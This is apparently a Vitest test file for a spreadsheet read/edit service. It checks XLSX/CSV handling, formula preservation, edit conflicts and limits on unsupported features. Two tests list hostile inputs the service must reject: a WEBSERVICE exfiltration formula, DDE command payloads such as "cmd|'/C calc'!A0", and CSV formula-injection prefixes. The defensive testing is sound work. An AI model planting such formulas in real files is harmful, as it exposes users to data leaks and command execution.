import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import ExcelJS from 'exceljs';
import JSZip from 'jszip';
import * as XLSX from 'xlsx';

const mocks = vi.hoisted(() => ({
  projectRoot: '',
}));

vi.mock('../src/main/services/project.js', () => ({
  validateProjectRootIsolation: () => ({ ok: true }),
  getProjectById: (projectId: string) =>
    projectId === 'proj_test' ? { id: projectId, docs_dir: mocks.projectRoot } : null,
}));

import { ProjectFileError } from '../src/main/services/project-file.js';
import {
  editSpreadsheetFile,
  parseSpreadsheetRange,
  readSpreadsheetFile,
  validateSpreadsheetBuffer,
} from '../src/services/structured-files/spreadsheet-file.js';

const expectProjectFileError = async (
  action: () => unknown | Promise<unknown>,
  code: string,
): Promise<void> => {
  try {
    await action();
    throw new Error(`预期抛出 ${code}`);
  } catch (error) {
    expect(error).toBeInstanceOf(ProjectFileError);
    expect((error as ProjectFileError).code).toBe(code);
  }
};

const writeWorkbook = async (filePath: string): Promise<void> => {
  const workbook = new ExcelJS.Workbook();
  const sheet = workbook.addWorksheet('Balance');
  sheet.getCell('A1').value = '名称';
  sheet.getCell('A1').font = { bold: true, color: { argb: 'FFFFFFFF' } };
  sheet.getCell('A1').fill = {
    type: 'pattern',
    pattern: 'solid',
    fgColor: { argb: 'FF1F4E78' },
  };
  sheet.getCell('B1').value = 10;
  sheet.getCell('C1').value = { formula: 'SUM(B1:B1)', result: 10 };
  sheet.getCell('C1').numFmt = '0.00';
  sheet.getCell('A2').value = 'Boss';
  sheet.getCell('B2').value = 100;
  fs.writeFileSync(filePath, Buffer.from(await workbook.xlsx.writeBuffer()));
};

describe('结构化表格文件读写', () => {
  beforeEach(() => {
    mocks.projectRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'linggan-sheet-file-'));
  });

  afterEach(() => {
    fs.rmSync(mocks.projectRoot, { recursive: true, force: true });
  });

  it('带命名空间前缀的 XLSX 可兼容读取和导入，但拒绝不安全写回', async () => {
    const filePath = path.join(mocks.projectRoot, 'prefixed.xlsx');
    await writeWorkbook(filePath);
    const zip = await JSZip.loadAsync(fs.readFileSync(filePath));
    zip.file(
      'xl/workbook.xml',
      '<?xml version="1.0" encoding="UTF-8"?>' +
        '<x:workbook xmlns:x="http://schemas.openxmlformats.org/spreadsheetml/2006/main" ' +
        'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">' +
        '<x:sheets><x:sheet name="Balance" sheetId="1" r:id="rId4"/></x:sheets>' +
        '</x:workbook>',
    );
    const original = await zip.generateAsync({ type: 'nodebuffer' });
    fs.writeFileSync(filePath, original);
    await expect(validateSpreadsheetBuffer(original, '.xlsx')).resolves.toBeUndefined();
    const first = await readSpreadsheetFile('proj_test', 'prefixed.xlsx', {
      sheet: 'Balance',
      range: 'A1:C2',
      rowLimit: 1,
    });
    expect(first.format).toBe('xlsx');
    expect(first.compatibilityReadOnly).toBe(true);
    expect(first.rows).toEqual([
      ['名称', 10, { formula: 'SUM(B1:B1)', result: 10, numberFormat: '0.00' }],
    ]);
    expect(first.nextRowOffset).toBe(1);
    const second = await readSpreadsheetFile('proj_test', 'prefixed.xlsx', {
      range: 'A1:C2',
      rowOffset: 1,
      rowLimit: 1,
    });
    expect(second.rows).toEqual([['Boss', 100, null]]);
    await expectProjectFileError(
      () => readSpreadsheetFile('proj_test', 'prefixed.xlsx', { sheet: 'missing' }),
      'SHEET_NOT_FOUND',
    );
    await expectProjectFileError(
      () =>
        editSpreadsheetFile('proj_test', 'prefixed.xlsx', {
          range: 'A1',
          values: [['changed']],
          expectedSha256: first.sha256,
        }),
      'UNSUPPORTED_XLSX_FEATURE',
    );
    expect(fs.readFileSync(filePath).equals(original)).toBe(true);
  });

  it('解析 A1 范围并拒绝反向或越界范围', () => {
    expect(parseSpreadsheetRange('b2:D4')).toEqual({
      startRow: 2,
      startColumn: 2,
      endRow: 4,
      endColumn: 4,
    });
    expect(() => parseSpreadsheetRange('B2:A1')).toThrow(ProjectFileError);
    expect(() => parseSpreadsheetRange('XFE1')).toThrow(ProjectFileError);
    expect(() => parseSpreadsheetRange('A0')).toThrow(ProjectFileError);
  });

  it('锚点扩展后的写入区域也不能越过 Excel 边界', async () => {
    await expectProjectFileError(
      () =>
        editSpreadsheetFile('proj_test', 'overflow.xlsx', {
          range: 'XFD1048576',
          values: [[1, 2]],
          createIfMissing: true,
        }),
      'INVALID_RANGE',
    );
  });

  it('读取 XLSX 工作表、公式、格式和分页范围', async () => {
    await writeWorkbook(path.join(mocks.projectRoot, 'balance.xlsx'));

    const first = await readSpreadsheetFile('proj_test', 'balance.xlsx', {
      sheet: 'Balance',
      range: 'A1:C2',
      rowLimit: 1,
    });
    expect(first.format).toBe('xlsx');
    expect(first.selectedRange).toBe('A1:C1');
    expect(first.rows).toEqual([
      ['名称', 10, { formula: 'SUM(B1:B1)', result: 10, numberFormat: '0.00' }],
    ]);
    expect(first.nextRowOffset).toBe(1);

    const second = await readSpreadsheetFile('proj_test', 'balance.xlsx', {
      sheet: 'Balance',
      range: 'A1:C2',
      rowOffset: first.nextRowOffset!,
      rowLimit: 1,
    });
    expect(second.selectedRange).toBe('A2:C2');
    expect(second.rows).toEqual([['Boss', 100, null]]);
    expect(second.nextRowOffset).toBeNull();
  });

  it('列出多个工作表并读取显式选择的工作表', async () => {
    const workbook = new ExcelJS.Workbook();
    workbook.addWorksheet('策划参数').getCell('A1').value = '默认页';
    const economy = workbook.addWorksheet('经济系统');
    economy.addRow(['资源', '初始值']);
    economy.addRow(['金币', 500]);
    fs.writeFileSync(
      path.join(mocks.projectRoot, 'multi-sheet.xlsx'),
      Buffer.from(await workbook.xlsx.writeBuffer()),
    );

    const result = await readSpreadsheetFile('proj_test', 'multi-sheet.xlsx', {
      sheet: '经济系统',
    });

    expect(result.sheets.map((sheet) => sheet.name)).toEqual(['策划参数', '经济系统']);
    expect(result.selectedSheet).toBe('经济系统');
    expect(result.rows).toEqual([
      ['资源', '初始值'],
      ['金币', 500],
    ]);
  });

  it('共享公式从属格返回平移后的真实公式，而不是主格地址', async () => {
    const workbook = new ExcelJS.Workbook();
    const sheet = workbook.addWorksheet('Shared');
    sheet.getCell('A1').value = 1;
    sheet.getCell('A2').value = 2;
    sheet.fillFormula('B1:B2', 'A1*2', [2, 4]);
    fs.writeFileSync(
      path.join(mocks.projectRoot, 'shared-formula.xlsx'),
      Buffer.from(await workbook.xlsx.writeBuffer()),
    );

    const result = await readSpreadsheetFile('proj_test', 'shared-formula.xlsx', {
      range: 'B1:B2',
    });
    expect(result.rows).toEqual([
      [{ formula: 'A1*2', result: 2 }],
      [{ formula: 'A2*2', result: 4 }],
    ]);
  });

  it('无显式 range 时使用真实维度读取稀疏工作表', async () => {
    const workbook = new ExcelJS.Workbook();
    const sheet = workbook.addWorksheet('Sparse');
    sheet.getCell('Z10').value = '远端值';
    fs.writeFileSync(
      path.join(mocks.projectRoot, 'sparse.xlsx'),
      Buffer.from(await workbook.xlsx.writeBuffer()),
    );

    const result = await readSpreadsheetFile('proj_test', 'sparse.xlsx');
    expect(result.selectedRange).toBe('Z10:Z10');
    expect(result.rows).toEqual([['远端值']]);
  });

  it('允许读取跨度极大但真实单元格很少的稀疏 XLSX', async () => {
    const workbook = new ExcelJS.Workbook();
    const sheet = workbook.addWorksheet('ExtremeSparse');
    sheet.getCell('A1').value = '起点';
    sheet.getCell('XFD1048576').value = '终点';
    fs.writeFileSync(
      path.join(mocks.projectRoot, 'extreme-sparse.xlsx'),
      Buffer.from(await workbook.xlsx.writeBuffer()),
    );

    const result = await readSpreadsheetFile('proj_test', 'extreme-sparse.xlsx', {
      range: 'XFD1048576',
    });
    expect(result.rows).toEqual([['终点']]);
    expect(result.sheets[0]).toMatchObject({ rows: 1_048_576, columns: 16_384 });
  });

  it('首行普通字符串单元格也受读取输出预算约束', async () => {
    const workbook = new ExcelJS.Workbook();
    workbook.addWorksheet('LargeCell').getCell('A1').value = 'x'.repeat(2_000_000);
    fs.writeFileSync(
      path.join(mocks.projectRoot, 'large-cell.xlsx'),
      Buffer.from(await workbook.xlsx.writeBuffer()),
    );

    const result = await readSpreadsheetFile('proj_test', 'large-cell.xlsx');
    expect(JSON.stringify(result.rows).length).toBeLessThan(1_000);
    expect(result.rows[0][0]).toBe(`${'x'.repeat(300)}...（单元格已截断）`);
  });

  it('局部写入 XLSX 后保留未修改单元格的样式、公式和数值格式', async () => {
    const filePath = path.join(mocks.projectRoot, 'balance.xlsx');
    await writeWorkbook(filePath);
    const before = await readSpreadsheetFile('proj_test', 'balance.xlsx');

    const result = await editSpreadsheetFile('proj_test', 'balance.xlsx', {
      sheet: 'Balance',
      range: 'B1',
      values: [[25]],
      expectedSha256: before.sha256,
    });
    expect(result.sha256).not.toBe(before.sha256);

    const workbook = new ExcelJS.Workbook();
    await workbook.xlsx.load(fs.readFileSync(filePath));
    const sheet = workbook.getWorksheet('Balance')!;
    expect(sheet.getCell('B1').value).toBe(25);
    expect(sheet.getCell('A1').font.bold).toBe(true);
    expect(sheet.getCell('A1').fill).toMatchObject({
      type: 'pattern',
      pattern: 'solid',
      fgColor: { argb: 'FF1F4E78' },
    });
    expect(sheet.getCell('C1').value).toMatchObject({ formula: 'SUM(B1:B1)', result: 10 });
    expect(sheet.getCell('C1').numFmt).toBe('0.00');
  });

  it('拒绝局部覆盖共享公式或数组公式范围', async () => {
    const filePath = path.join(mocks.projectRoot, 'formula-groups.xlsx');
    const workbook = new ExcelJS.Workbook();
    const sheet = workbook.addWorksheet('FormulaGroups');
    sheet.getCell('A1').value = 1;
    sheet.getCell('A2').value = 2;
    sheet.fillFormula('B1:B2', 'A1*2', [2, 4]);
    sheet.fillFormula('C1:C2', 'SUM(A1:A2)', [3, 3], 'array');
    fs.writeFileSync(filePath, Buffer.from(await workbook.xlsx.writeBuffer()));
    const before = await readSpreadsheetFile('proj_test', 'formula-groups.xlsx');
    const original = fs.readFileSync(filePath);

    for (const range of ['B1', 'B2', 'C1', 'C2']) {
      await expectProjectFileError(
        () =>
          editSpreadsheetFile('proj_test', 'formula-groups.xlsx', {
            range,
            values: [[99]],
            expectedSha256: before.sha256,
          }),
        'PROTECTED_FORMULA_RANGE',
      );
    }
    expect(fs.readFileSync(filePath)).toEqual(original);
  });

  it('受保护工作表保持只读，不绕过用户的防改设置', async () => {
    const filePath = path.join(mocks.projectRoot, 'protected.xlsx');
    const workbook = new ExcelJS.Workbook();
    const sheet = workbook.addWorksheet('Protected');
    sheet.getCell('A1').value = '原值';
    await sheet.protect('secret');
    fs.writeFileSync(filePath, Buffer.from(await workbook.xlsx.writeBuffer()));
    const before = await readSpreadsheetFile('proj_test', 'protected.xlsx');
    const original = fs.readFileSync(filePath);

    await expectProjectFileError(
      () =>
        editSpreadsheetFile('proj_test', 'protected.xlsx', {
          range: 'A1',
          values: [['不应写入']],
          expectedSha256: before.sha256,
        }),
      'PROTECTED_WORKSHEET_READ_ONLY',
    );
    expect(fs.readFileSync(filePath)).toEqual(original);
  });

  it('拒绝写回 ExcelJS 无法保留的工作簿保护、共享设置和方案数据', async () => {
    const cases = [
      {
        name: 'workbook-protection',
        part: 'xl/workbook.xml',
        mutate: (xml: string) =>
          xml.replace('</sheets>', '</sheets><workbookProtection lockStructure="1"/>'),
      },
      {
        name: 'file-sharing',
        part: 'xl/workbook.xml',
        mutate: (xml: string) =>
          xml.replace(/(<workbook\b[^>]*>)/, '$1<fileSharing readOnlyRecommended="1"/>'),
      },
      {
        name: 'what-if-scenario',
        part: 'xl/worksheets/sheet1.xml',
        mutate: (xml: string) =>
          xml.replace(
            '</sheetData>',
            '</sheetData><scenarios><scenario name="Baseline"><inputCells r="B1" val="10"/></scenario></scenarios>',
          ),
      },
    ];

    for (const item of cases) {
      const filePath = path.join(mocks.projectRoot, `${item.name}.xlsx`);
      await writeWorkbook(filePath);
      const zip = await JSZip.loadAsync(fs.readFileSync(filePath));
      const part = zip.file(item.part);
      if (!part) throw new Error(`${item.part} missing`);
      zip.file(item.part, item.mutate(await part.async('string')));
      fs.writeFileSync(filePath, await zip.generateAsync({ type: 'nodebuffer' }));
      const before = await readSpreadsheetFile('proj_test', `${item.name}.xlsx`);
      const original = fs.readFileSync(filePath);

      await expectProjectFileError(
        () =>
          editSpreadsheetFile('proj_test', `${item.name}.xlsx`, {
            range: 'B1',
            values: [[20]],
            expectedSha256: before.sha256,
          }),
        'UNSUPPORTED_XLSX_FEATURE',
      );
      expect(fs.readFileSync(filePath)).toEqual(original);
    }
  });

  it('写入 XLSX 前拒绝会被 OOXML 库静默删除的非法 XML 字符', async () => {
    for (const [fileName, value] of [
      ['text.xlsx', 'a\u0000b'],
      ['formula.xlsx', { formula: 'A1\u0000+1', result: 1 }],
      ['formula-result.xlsx', { formula: '1+1', result: 'a\ud800b' }],
    ] as const) {
      await expectProjectFileError(
        () =>
          editSpreadsheetFile('proj_test', fileName, {
            range: 'A1',
            values: [[value]],
            createIfMissing: true,
          }),
        'INVALID_SPREADSHEET_VALUES',
      );
      expect(fs.existsSync(path.join(mocks.projectRoot, fileName))).toBe(false);
    }
  });

  it('读取时标注合并从属格，写入从属格时拒绝误改主单元格', async () => {
    const filePath = path.join(mocks.projectRoot, 'merged.xlsx');
    const workbook = new ExcelJS.Workbook();
    const sheet = workbook.addWorksheet('Merged');
    sheet.mergeCells('A1:B1');
    sheet.getCell('A1').value = '合并标题';
    fs.writeFileSync(filePath, Buffer.from(await workbook.xlsx.writeBuffer()));

    const before = await readSpreadsheetFile('proj_test', 'merged.xlsx', { range: 'A1:B1' });
    expect(before.rows).toEqual([['合并标题', { mergedInto: 'A1' }]]);
    await expectProjectFileError(
      () =>
        editSpreadsheetFile('proj_test', 'merged.xlsx', {
          range: 'B1',
          values: [['不应写入']],
          expectedSha256: before.sha256,
        }),
      'MERGED_CELL_TARGET',
    );
    expect(
      (await readSpreadsheetFile('proj_test', 'merged.xlsx', { range: 'A1:B1' })).rows,
    ).toEqual([['合并标题', { mergedInto: 'A1' }]]);
  });

  it('新建 XLSX 时支持二维区域和公式对象', async () => {
    await editSpreadsheetFile('proj_test', 'created.xlsx', {
      sheet: 'Data',
      range: 'A1',
      values: [
        ['单价', '数量', '合计'],
        [5, 3, { formula: 'A2*B2', result: 15 }],
      ],
      createIfMissing: true,
    });

    const read = await readSpreadsheetFile('proj_test', 'created.xlsx', {
      sheet: 'Data',
      range: 'A1:C2',
    });
    expect(read.rows).toEqual([
      ['单价', '数量', '合计'],
      [5, 3, { formula: 'A2*B2', result: 15 }],
    ]);
  });

  it('XLSX 拒绝外联、外部交互和 DDE 公式，但保留普通本地公式', async () => {
    const dangerousFormulas = [
      'WEBSERVICE("https://example.invalid/?value="&A1)',
      '_xlfn.HYPERLINK("file:///C:/Windows/system.ini","open")',
      'RTD("malicious.component",,A1)',
      "cmd|'/C calc'!A0",
      "'[external.xlsx]Sheet1'!A1",
      'INDIRECT("\'[external.xlsx]Sheet1\'!A1")',
      'IMAGE("https://example.invalid/pixel.png")',
      'STOCKHISTORY("MSFT")',
    ];

    for (const [index, formula] of dangerousFormulas.entries()) {
      const fileName = `dangerous-formula-${index}.xlsx`;
      await expectProjectFileError(
        () =>
          editSpreadsheetFile('proj_test', fileName, {
            range: 'A1',
            values: [[{ formula, result: 0 }]],
            createIfMissing: true,
          }),
        'DANGEROUS_SPREADSHEET_FORMULA',
      );
      expect(fs.existsSync(path.join(mocks.projectRoot, fileName))).toBe(false);
    }

    await editSpreadsheetFile('proj_test', 'safe-formulas.xlsx', {
      sheet: 'Data',
      range: 'A1:D2',
      values: [
        [1, 2, 3, 'https://example.invalid/plain-text-is-data'],
        [
          { formula: 'SUM(A1:C1)', result: 6 },
          { formula: 'IF(A1>0,A1*B1,0)', result: 2 },
          { formula: "'Data'!A1+$B$1", result: 3 },
          { formula: '="local text"', result: 'local text' },
        ],
      ],
      createIfMissing: true,
    });
    const safe = await readSpreadsheetFile('proj_test', 'safe-formulas.xlsx', {
      sheet: 'Data',
      range: 'A2:D2',
    });
    expect(safe.rows[0]).toEqual([
      { formula: 'SUM(A1:C1)', result: 6 },
      { formula: 'IF(A1>0,A1*B1,0)', result: 2 },
      { formula: "'Data'!A1+$B$1", result: 3 },
      { formula: '"local text"', result: 'local text' },
    ]);
  });

  it('修改其他单元格时拒绝携带已有危险公式触发工作簿重算', async () => {
    const filePath = path.join(mocks.projectRoot, 'existing-dangerous-formula.xlsx');
    const workbook = new ExcelJS.Workbook();
    const sheet = workbook.addWorksheet('Data');
    sheet.getCell('A1').value = 1;
    sheet.getCell('B1').value = {
      formula: 'WEBSERVICE("https://example.invalid/?value="&A1)',
      result: '#VALUE!',
    };
    fs.writeFileSync(filePath, Buffer.from(await workbook.xlsx.writeBuffer()));
    const before = await readSpreadsheetFile('proj_test', 'existing-dangerous-formula.xlsx');
    const original = fs.readFileSync(filePath);

    await expectProjectFileError(
      () =>
        editSpreadsheetFile('proj_test', 'existing-dangerous-formula.xlsx', {
          range: 'A1',
          values: [[2]],
          expectedSha256: before.sha256,
        }),
      'DANGEROUS_SPREADSHEET_FORMULA',
    );
    expect(fs.readFileSync(filePath)).toEqual(original);

    await editSpreadsheetFile('proj_test', 'existing-dangerous-formula.xlsx', {
      range: 'B1',
      values: [['已移除危险公式']],
      expectedSha256: before.sha256,
    });
    expect(
      (
        await readSpreadsheetFile('proj_test', 'existing-dangerous-formula.xlsx', {
          range: 'A1:B1',
        })
      ).rows,
    ).toEqual([[1, '已移除危险公式']]);
  });

  it('读取并局部改写包含逗号、引号和换行的 CSV', async () => {
    const filePath = path.join(mocks.projectRoot, 'dialogue.csv');
    fs.writeFileSync(
      filePath,
      '\ufeffid,text\r\n1,"hello, world"\r\n2,"line 1\nline 2"\r\n',
      'utf8',
    );
    const before = await readSpreadsheetFile('proj_test', 'dialogue.csv');
    expect(before.rows).toEqual([
      ['id', 'text'],
      ['1', 'hello, world'],
      ['2', 'line 1\nline 2'],
    ]);

    await editSpreadsheetFile('proj_test', 'dialogue.csv', {
      range: 'B2',
      values: [['updated, value']],
      expectedSha256: before.sha256,
    });
    const after = await readSpreadsheetFile('proj_test', 'dialogue.csv');
    expect(after.rows[1]).toEqual(['1', 'updated, value']);
    expect(after.rows[2]).toEqual(['2', 'line 1\nline 2']);
    const serialized = fs.readFileSync(filePath, 'utf8');
    expect(serialized.charCodeAt(0)).toBe(0xfeff);
    expect(serialized).toContain('\r\n');
  });

  it('CSV/TSV 拒绝可被 Excel 或 WPS 解释为公式的文本前缀', async () => {
    for (const [index, value] of [
      '=1+1',
      '+cmd|calc',
      '-2+3',
      '@SUM(A1:A2)',
      ' \t=1+1',
    ].entries()) {
      const fileName = `formula-injection-${index}.csv`;
      await expectProjectFileError(
        () =>
          editSpreadsheetFile('proj_test', fileName, {
            range: 'A1',
            values: [[value]],
            createIfMissing: true,
          }),
        'DANGEROUS_SPREADSHEET_TEXT',
      );
      expect(fs.existsSync(path.join(mocks.projectRoot, fileName))).toBe(false);
    }

    await editSpreadsheetFile('proj_test', 'safe-values.csv', {
      range: 'A1:B1',
      values: [[-1, "'=literal"]],
      createIfMissing: true,
    });
    expect((await readSpreadsheetFile('proj_test', 'safe-values.csv')).rows[0]).toEqual([
      '-1',
      "'=literal",
    ]);
  });

  it('在扩容二维数组前拒绝写入超远 CSV 锚点', async () => {
    await expectProjectFileError(
      () =>
        editSpreadsheetFile('proj_test', 'remote.csv', {
          range: 'A1048576',
          values: [['远端值']],
          createIfMissing: true,
        }),
      'SPREADSHEET_LIMIT',
    );
    expect(fs.existsSync(path.join(mocks.projectRoot, 'remote.csv'))).toBe(false);
  });

  it('旧版 XLS 可读取，但任何写回都会明确拒绝', async () => {
    const sheet = XLSX.utils.aoa_to_sheet([
      ['名称', '数值'],
      ['生命', 100],
    ]);
    const workbook = XLSX.utils.book_new();
    XLSX.utils.book_append_sheet(workbook, sheet, 'Legacy');
    const output = XLSX.write(workbook, { type: 'buffer', bookType: 'biff8' });
    fs.writeFileSync(path.join(mocks.projectRoot, 'legacy.xls'), Buffer.from(output));

    const read = await readSpreadsheetFile('proj_test', 'legacy.xls', { sheet: 'Legacy' });
    expect(read.legacyReadOnly).toBe(true);
    expect(read.rows.slice(0, 2)).toEqual([
      ['名称', '数值'],
      ['生命', 100],
    ]);

    await expectProjectFileError(
      () =>
        editSpreadsheetFile('proj_test', 'legacy.xls', {
          range: 'B2',
          values: [[120]],
          expectedSha256: read.sha256,
        }),
      'LEGACY_XLS_READ_ONLY',
    );
  });

  it('陈旧哈希不覆盖表格，CSV/TSV 不接受公式对象', async () => {
    const filePath = path.join(mocks.projectRoot, 'data.csv');
    fs.writeFileSync(filePath, 'a,b\n1,2\n');
    const before = await readSpreadsheetFile('proj_test', 'data.csv');
    fs.writeFileSync(filePath, 'a,b\n1,changed\n');

    await expectProjectFileError(
      () =>
        editSpreadsheetFile('proj_test', 'data.csv', {
          range: 'B2',
          values: [['agent']],
          expectedSha256: before.sha256,
        }),
      'FILE_CHANGED',
    );
    expect(fs.readFileSync(filePath, 'utf8')).toBe('a,b\n1,changed\n');

    const current = await readSpreadsheetFile('proj_test', 'data.csv');
    await expectProjectFileError(
      () =>
        editSpreadsheetFile('proj_test', 'data.csv', {
          range: 'B2',
          values: [[{ formula: '1+1', result: 2 }]],
          expectedSha256: current.sha256,
        }),
      'INVALID_SPREADSHEET_VALUES',
    );
  });

  it('拒绝无效 UTF-8 的 CSV，并保证编辑不会把原文件重写为乱码', async () => {
    const filePath = path.join(mocks.projectRoot, 'legacy-encoding.csv');
    const original = Buffer.from([0x6e, 0x61, 0x6d, 0x65, 0x0a, 0xc4, 0xe3, 0xba, 0xc3]);
    fs.writeFileSync(filePath, original);

    await expectProjectFileError(
      () => readSpreadsheetFile('proj_test', 'legacy-encoding.csv'),
      'INVALID_TEXT_ENCODING',
    );
    await expectProjectFileError(
      () =>
        editSpreadsheetFile('proj_test', 'legacy-encoding.csv', {
          range: 'A1',
          values: [['updated']],
          expectedSha256: '0'.repeat(64),
        }),
      'INVALID_TEXT_ENCODING',
    );
    expect(fs.readFileSync(filePath)).toEqual(original);
  });

  it('在构建二维数组前拒绝超出单元格预算的 CSV', async () => {
    const filePath = path.join(mocks.projectRoot, 'too-many-cells.csv');
    fs.writeFileSync(filePath, ','.repeat(250_000), 'utf8');
    await expectProjectFileError(
      () => readSpreadsheetFile('proj_test', 'too-many-cells.csv'),
      'SPREADSHEET_LIMIT',
    );
  });

  it('拒绝会在写回时丢失自定义 OOXML 部件的工作簿', async () => {
    const filePath = path.join(mocks.projectRoot, 'custom-part.xlsx');
    await writeWorkbook(filePath);
    const zip = await import('jszip').then(({ default: JSZip }) =>
      JSZip.loadAsync(fs.readFileSync(filePath)),
    );
    zip.file('customXml/game-design.xml', '<design />');
    fs.writeFileSync(filePath, await zip.generateAsync({ type: 'nodebuffer' }));
    const before = await readSpreadsheetFile('proj_test', 'custom-part.xlsx');

    await expectProjectFileError(
      () =>
        editSpreadsheetFile('proj_test', 'custom-part.xlsx', {
          range: 'B1',
          values: [[20]],
          expectedSha256: before.sha256,
        }),
      'UNSUPPORTED_XLSX_FEATURE',
    );
  });

  it('拒绝会被重写器静默删除的工作表扩展节点', async () => {
    const filePath = path.join(mocks.projectRoot, 'worksheet-extension.xlsx');
    await writeWorkbook(filePath);
    const zip = await import('jszip').then(({ default: JSZip }) =>
      JSZip.loadAsync(fs.readFileSync(filePath)),
    );
    const sheetPart = zip.file('xl/worksheets/sheet1.xml');
    if (!sheetPart) throw new Error('sheet1.xml missing');
    const source = await sheetPart.async('string');
    zip.file(
      'xl/worksheets/sheet1.xml',
      source.replace('</worksheet>', '<extLst><ext uri="urn:test"/></extLst></worksheet>'),
    );
    fs.writeFileSync(filePath, await zip.generateAsync({ type: 'nodebuffer' }));
    const before = await readSpreadsheetFile('proj_test', 'worksheet-extension.xlsx');

    await expectProjectFileError(
      () =>
        editSpreadsheetFile('proj_test', 'worksheet-extension.xlsx', {
          range: 'B1',
          values: [[20]],
          expectedSha256: before.sha256,
        }),
      'UNSUPPORTED_XLSX_FEATURE',
    );
  });

  it('创建 XLSX 时拒绝会被库截断或 Excel 禁止的工作表名', async () => {
    for (const sheet of ['a'.repeat(32), 'combat/balance', "'hidden"] as const) {
      await expectProjectFileError(
        () =>
          editSpreadsheetFile('proj_test', `${sheet.length}.xlsx`, {
            sheet,
            range: 'A1',
            values: [[1]],
            createIfMissing: true,
          }),
        'INVALID_SHEET_NAME',
      );
    }
  });

  it('拒绝写回会被静默删除的未知样式扩展', async () => {
    const filePath = path.join(mocks.projectRoot, 'styles-extension.xlsx');
    await writeWorkbook(filePath);
    const zip = await import('jszip').then(({ default: JSZip }) =>
      JSZip.loadAsync(fs.readFileSync(filePath)),
    );
    const stylesPart = zip.file('xl/styles.xml');
    if (!stylesPart) throw new Error('styles.xml missing');
    const source = await stylesPart.async('string');
    zip.file(
      'xl/styles.xml',
      source.replace('</extLst>', '<ext uri="urn:linggan-test"><custom/></ext></extLst>'),
    );
    fs.writeFileSync(filePath, await zip.generateAsync({ type: 'nodebuffer' }));
    const before = await readSpreadsheetFile('proj_test', 'styles-extension.xlsx');

    await expectProjectFileError(
      () =>
        editSpreadsheetFile('proj_test', 'styles-extension.xlsx', {
          range: 'B1',
          values: [[20]],
          expectedSha256: before.sha256,
        }),
      'UNSUPPORTED_XLSX_FEATURE',
    );
  });

  it('在 ExcelJS 构建工作簿对象前拒绝嵌套过深的 XML 部件', async () => {
    const filePath = path.join(mocks.projectRoot, 'deep-xml.xlsx');
    await writeWorkbook(filePath);
    const zip = await JSZip.loadAsync(fs.readFileSync(filePath));
    const stylesPart = zip.file('xl/styles.xml');
    if (!stylesPart) throw new Error('styles.xml missing');
    const nested = `${'<deep>'.repeat(130)}x${'</deep>'.repeat(130)}`;
    zip.file(
      'xl/styles.xml',
      (await stylesPart.async('string')).replace('</styleSheet>', `${nested}</styleSheet>`),
    );
    fs.writeFileSync(filePath, await zip.generateAsync({ type: 'nodebuffer' }));

    await expectProjectFileError(
      () => readSpreadsheetFile('proj_test', 'deep-xml.xlsx'),
      'SPREADSHEET_XML_LIMIT',
    );
  });
});
